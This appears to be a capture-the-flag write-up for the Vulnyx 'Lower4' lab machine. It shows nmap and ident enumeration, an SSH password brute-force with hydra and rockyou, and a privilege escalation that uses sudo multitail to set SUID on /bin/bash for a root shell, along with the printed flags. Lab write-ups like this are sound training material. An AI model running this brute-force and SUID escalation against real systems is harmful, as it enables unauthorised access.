---
date: 2025-03-20T16:00:17+08:00
title : 'Vulnyx-Lower4'
categories:
  - Target Machine
tags:
  - vulnyx
---

```text
$ nmap -sVC -O 192.168.31.120 -p 22,80,113 -o nmapscan/nmap_tcp
Starting Nmap 7.95 ( https://nmap.org ) at 2025-03-20 04:04 EDT
Nmap scan report for lower4 (192.168.31.120)
Host is up (0.00098s latency).

PORT    STATE SERVICE VERSION
22/tcp  open  ssh     OpenSSH 8.4p1 Debian 5+deb11u1 (protocol 2.0)
| ssh-hostkey:
|   3072 f0:e6:24:fb:9e:b0:7a:1a:bd:f7:b1:85:23:7f:b1:6f (RSA)
|   256 99:c8:74:31:45:10:58:b0:ce:cc:63:b4:7a:82:57:3d (ECDSA)
|_  256 60:da:3e:31:38:fa:b5:49:ab:48:c3:43:2c:9f:d1:32 (ED25519)
|_auth-owners: root
80/tcp  open  http    Apache httpd 2.4.56 ((Debian))
|_http-server-header: Apache/2.4.56 (Debian)
|_http-title: Apache2 Debian Default Page: It works
113/tcp open  ident?
|_auth-owners: lucifer
MAC Address: 08:00:27:03:94:A1 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|router
Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 79.33 seconds

$ ident-user-enum 192.168.31.120 113 80 22
ident-user-enum v1.0 ( http://pentestmonkey.net/tools/ident-user-enum )

192.168.31.120:113      lucifer
192.168.31.120:80       <unknown>
192.168.31.120:22       root

$ hydra -l lucifer -P /usr/share/wordlists/rockyou.txt ssh://192.168.143.191 -I
[22][ssh] host: 192.168.31.120   login: lucifer   password: 789456123

$ ssh lucifer@192.168.31.120
lucifer@lower4:~$ id
uid=1000(lucifer) gid=1000(lucifer) grupos=1000(lucifer)

lucifer@lower4:~$ cat user.txt
8e99e9f5a7d2d7a067314e34d9fd957f

lucifer@lower4:~$ sudo multitail
```

按下 A

之后出现

按下 C,输入 chmod +s /bin/bash

选择好相应的termimal的环境，并重复一遍命令

之后执行成功，退出就好了

```text
lucifer@lower4:~$ ls -la /bin/bash
-rwsr-sr-x 1 root root 1234376 mar 27  2022 /bin/bash

lucifer@lower4:~$ ls -la /bin/bash
-rwsr-sr-x 1 root root 1234376 mar 27  2022 /bin/bash
lucifer@lower4:~$ bash -p
bash-5.1# id
uid=1000(lucifer) gid=1000(lucifer) euid=0(root) egid=0(root) grupos=0(root),1000(lucifer)

bash-5.1# cat root.txt
c07db370f9e16dcde97d554b38c9c08e
```
